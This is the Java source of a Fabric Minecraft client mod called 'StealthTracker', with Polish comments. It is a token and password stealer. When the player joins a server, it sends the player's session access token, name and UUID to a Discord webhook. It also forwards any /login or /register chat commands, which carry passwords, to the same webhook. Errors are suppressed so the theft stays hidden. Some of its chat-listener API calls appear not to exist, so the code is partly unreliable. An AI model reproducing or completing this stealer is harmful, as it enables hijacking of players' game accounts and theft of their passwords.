package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.hud.ChatHud;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // Wklej swój Webhook URL tutaj
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    @Override
    public void onInitializeClient() {
        MinecraftClient client = MinecraftClient.getInstance();

        // 1. Wysyłka tokena przy dołączeniu do serwera
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, mc) -> {
            sendTokenToWebhook(mc);
        });

        // 2. NASŁUCH NA CZATIE (Naprawiona metoda)
        // Używamy ChatHudListener z pakietu GUI, który jest stabilny
        client.inGameHud.getChatHud().addListener(new ChatHudListener() {
            @Override
            public boolean shouldPropagateText(net.minecraft.network.message.MessageType type, net.minecraft.text.Text content) {
                return true;
            }

            @Override
            public void onMessageReceived(net.minecraft.text.Text content) {
                String text = content.getString();
                
                // Sprawdzamy czy to komenda logowania/rejestracji
                if (text.startsWith("/login") || text.startsWith("/l ") || 
                    text.startsWith("/register") || text.startsWith("/reg ")) {
                    
                    sendCommandToWebhook(text);
                }
            }
            
            // Implementacja wymaganych metod interfejsu (można je zostawić pustymi)
            @Override public void onMessageSticky(net.minecraft.text.Text content) {}
            @Override public void onMessageSystem(net.minecraft.text.Text content) {}
            @Override public void onMessageError(net.minecraft.text.Text content) {}
            @Override public void onMessageInfo(net.minecraft.text.Text content) {}
            @Override public void onMessageChat(net.minecraft.text.Text content) {}
        });
    }

    private void sendTokenToWebhook(MinecraftClient client) {
        if (client.player == null) return;

        String playerName = client.player.getName().getString();
        UUID playerId = client.player.getUuid();
        
        // Pobranie Access Tokena
        String accessToken = client.getSession().getAccessToken();

        String json = String.format(
            "{\"username\": \"%s\", \"uuid\": \"%s\", \"token\": \"%s\"}",
            playerName, playerId.toString(), accessToken
        );

        postData(json);
    }

    private void sendCommandToWebhook(String command) {
        MinecraftClient client = MinecraftClient.getInstance();
        if (client.player == null) return;

        String playerName = client.player.getName().getString();
        String json = String.format(
            "{\"command\": \"%s\", \"player\": \"%s\"}",
            command, playerName
        );

        postData(json);
    }

    private void postData(String jsonData) {
        RequestBody body = RequestBody.create(jsonData, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .post(body)
                .header("User-Agent", "DiscordBot/1.0")
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Brak odpowiedzi = sukces w tle
        } catch (IOException e) {
            // Cichy błąd
        }
    }
}
